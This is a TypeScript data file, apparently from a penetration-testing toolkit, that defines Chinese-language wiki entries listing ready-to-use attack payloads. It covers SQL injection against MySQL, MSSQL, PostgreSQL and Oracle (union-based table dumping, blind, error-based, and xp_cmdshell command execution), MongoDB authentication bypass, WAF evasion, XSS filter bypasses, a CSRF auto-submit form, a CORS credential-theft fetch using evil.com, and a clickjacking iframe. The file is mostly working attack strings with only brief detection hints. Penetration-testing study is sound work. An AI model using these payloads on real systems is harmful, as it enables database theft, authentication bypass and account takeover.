import { PAT, wiki } from "../build";

export const SQLI_ARTICLES = [
  wiki("mysql-sqli", "MySQL 注入 · 基础探测", "SQL 注入", ["mysql", "union", "sqli"], "探测、判断列数、Union 回显与拖库。", [
    { title: "① 探测", description: "布尔/报错差异。", payloads: ["' OR '1'='1", "' OR 1=1-- ", "1' AND '1'='2"] },
    { title: "② 列数", description: "ORDER BY / UNION NULL。", payloads: ["' ORDER BY 3-- ", "' UNION SELECT NULL,NULL,NULL-- "] },
    { title: "③ 回显位", description: "标记可见列。", payloads: ["' UNION SELECT 1,@@version,3-- ", "' UNION SELECT 1,database(),3-- "] },
    { title: "④ 拖库", description: "information_schema 枚举。", payloads: [
      "' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- ",
      "' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- ",
    ] },
  ], { chain: ["探测", "列数", "回显", "拖库"], references: [PAT.sqli] }),
  wiki("mysql-blind", "MySQL 注入 · 盲注", "SQL 注入", ["mysql", "盲注", "boolean", "time"], "布尔盲注与时间盲注 payload。", [
    { title: "布尔盲注", description: "通过页面差异判断真假。", payloads: [
      "1' AND SUBSTRING(database(),1,1)='a'-- ",
      "1' AND (SELECT COUNT(*) FROM users)>0-- ",
    ] },
    { title: "时间盲注", description: "利用 SLEEP 延时。", payloads: [
      "1' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)-- ",
      "1';SELECT IF(1=1,SLEEP(5),0)-- ",
    ] },
  ], { references: [PAT.sqli] }),
  wiki("mysql-error", "MySQL 注入 · 报错注入", "SQL 注入", ["mysql", "报错", "extractvalue"], "利用报错回显数据。", [
    { title: "报错函数", description: "extractvalue / updatexml。", payloads: [
      "1' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))-- ",
      "1' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)-- ",
    ] },
  ]),
  wiki("mssql-sqli", "MSSQL 注入 · 基础", "SQL 注入", ["mssql", "sqlserver", "stacked"], "SQL Server 特性与堆叠查询。", [
    { title: "探测", description: "单引号与布尔。", payloads: ["' OR '1'='1'--", "1' AND 1=1--", "1' AND 1=2--"] },
    { title: "堆叠查询", description: "多语句执行（需支持）。", payloads: ["'; WAITFOR DELAY '0:0:5'--", "'; EXEC xp_cmdshell 'whoami'--"] },
    { title: "信息收集", description: "系统表查询。", payloads: [
      "' UNION SELECT NULL,name,NULL FROM master..sysdatabases--",
      "' UNION SELECT NULL,name,NULL FROM sysobjects WHERE xtype='U'--",
    ] },
  ], { references: [PAT.sqli] }),
  wiki("pgsql-sqli", "PostgreSQL 注入 · 基础", "SQL 注入", ["postgresql", "pg", "sqli"], "PG 字符串拼接与 information_schema。", [
    { title: "探测", description: "单引号闭合。", payloads: ["' OR '1'='1'--", "1' AND '1'='1'--"] },
    { title: "拖库", description: "PG 系统目录。", payloads: [
      "' UNION SELECT NULL,version(),NULL--",
      "' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--",
    ] },
  ]),
  wiki("oracle-sqli", "Oracle 注入 · 基础", "SQL 注入", ["oracle", "sqli"], "Oracle 特有伪表 dual 与元数据。", [
    { title: "探测", description: "单引号与 dual。", payloads: ["' OR '1'='1", "1' AND 1=1--"] },
    { title: "元数据", description: "all_tables / user_tables。", payloads: [
      "' UNION SELECT NULL,banner,NULL FROM v$version WHERE ROWNUM=1--",
      "' UNION SELECT NULL,table_name,NULL FROM user_tables--",
    ] },
  ]),
  wiki("nosql-sqli", "NoSQL 注入 · MongoDB", "SQL 注入", ["nosql", "mongodb", "json"], "JSON 操作符与认证绕过。", [
    { title: "认证绕过", description: "操作符注入登录。", payloads: [
      '{"username":{"$ne":null},"password":{"$ne":null}}',
      '{"username":"admin","password":{"$regex":".*"}}',
    ] },
    { title: "JS 注入", description: "$where 等危险操作。", payloads: ['{"$where":"this.password.match(/.*/)"}', '{"username":{"$gt":""},"password":{"$gt":""}}'] },
  ]),
  wiki("sqli-waf", "SQL 注入 · WAF 绕过", "SQL 注入", ["waf", "绕过", "sqli"], "常见 WAF 过滤绕过技巧。", [
    { title: "编码与注释", description: "多重编码、内联注释。", payloads: ["/*!50000UNION*/ /*!50000SELECT*/", "%55nion %53elect", "uni%0bon sel%0bect"] },
    { title: "等价替换", description: "函数/空白替代。", payloads: ["|| 拼接", "0e0 科学计数", "TAB/换行代替空格"], tips: "配合 PentKit 编码绕过模块生成变体。" },
  ]),
];

export const XSS_ARTICLES = [
  wiki("xss-basic", "XSS · 上下文探测", "XSS 与前端", ["xss", "反射", "存储"], "HTML/属性/JS/URL 四类上下文 payload。", [
    { title: "HTML", description: "标签内注入。", payloads: ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"] },
    { title: "属性", description: "闭合属性注入事件。", payloads: ['" onfocus=alert(1) autofocus="', "' onmouseover=alert(1) '"] },
    { title: "JS", description: "字符串逃逸。", payloads: ["';alert(1)//", "${alert(1)}", "</script><script>alert(1)</script>"] },
    { title: "URL", description: "javascript 伪协议。", payloads: ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>"] },
  ], { chain: ["找点", "判上下文", "构造", "绕过", "利用"], references: [PAT.xss] }),
  wiki("xss-bypass", "XSS · 过滤绕过", "XSS 与前端", ["xss", "绕过", "waf"], "标签、事件、编码绕过。", [
    { title: "标签替代", description: "冷门标签与事件。", payloads: ["<details open ontoggle=alert(1)>", "<marquee onstart=alert(1)>", "<body onpageshow=alert(1)>"] },
    { title: "编码", description: "HTML/Unicode 实体。", payloads: ["<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>", "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"] },
  ]),
  wiki("csrf", "CSRF · 跨站请求伪造", "XSS 与前端", ["csrf", "token"], "检测与 PoC 构造要点。", [
    { title: "检测", description: "敏感操作是否校验 Referer/Token。", payloads: ["删除用户/改密/转账接口", "抓包重放去掉 Token", "跨域表单自动提交"] },
    { title: "PoC", description: "自动提交表单。", payloads: [
      '<form action="https://target.com/change_email" method="POST"><input name="email" value="attacker@test.com"><input type="submit"></form><script>document.forms[0].submit()</script>',
    ] },
  ]),
  wiki("cors", "CORS · 配置错误", "XSS 与前端", ["cors", "跨域"], "ACAO 反射 Origin 导致数据窃取。", [
    { title: "检测", description: "观察 ACAO / ACAC 头。", payloads: ["Origin: https://evil.com", "curl -H 'Origin: null' -I url"] },
    { title: "利用", description: "恶意页跨域读响应。", payloads: ["fetch(url,{credentials:'include'}).then(r=>r.text())", "需 ACAO 反射且 ACAC true 才能带 Cookie"] },
  ]),
  wiki("clickjack", "点击劫持", "XSS 与前端", ["clickjacking", "iframe"], "iframe 覆盖诱导点击。", [
    { title: "PoC", description: "透明 iframe 覆盖。", payloads: ['<iframe src="https://target.com/delete" style="opacity:0;position:absolute;top:0;left:0;width:100%;height:100%"></iframe>'] },
    { title: "防护检测", description: "X-Frame-Options / CSP frame-ancestors。", payloads: ["检查响应头是否禁止被嵌入"] },
  ]),
];
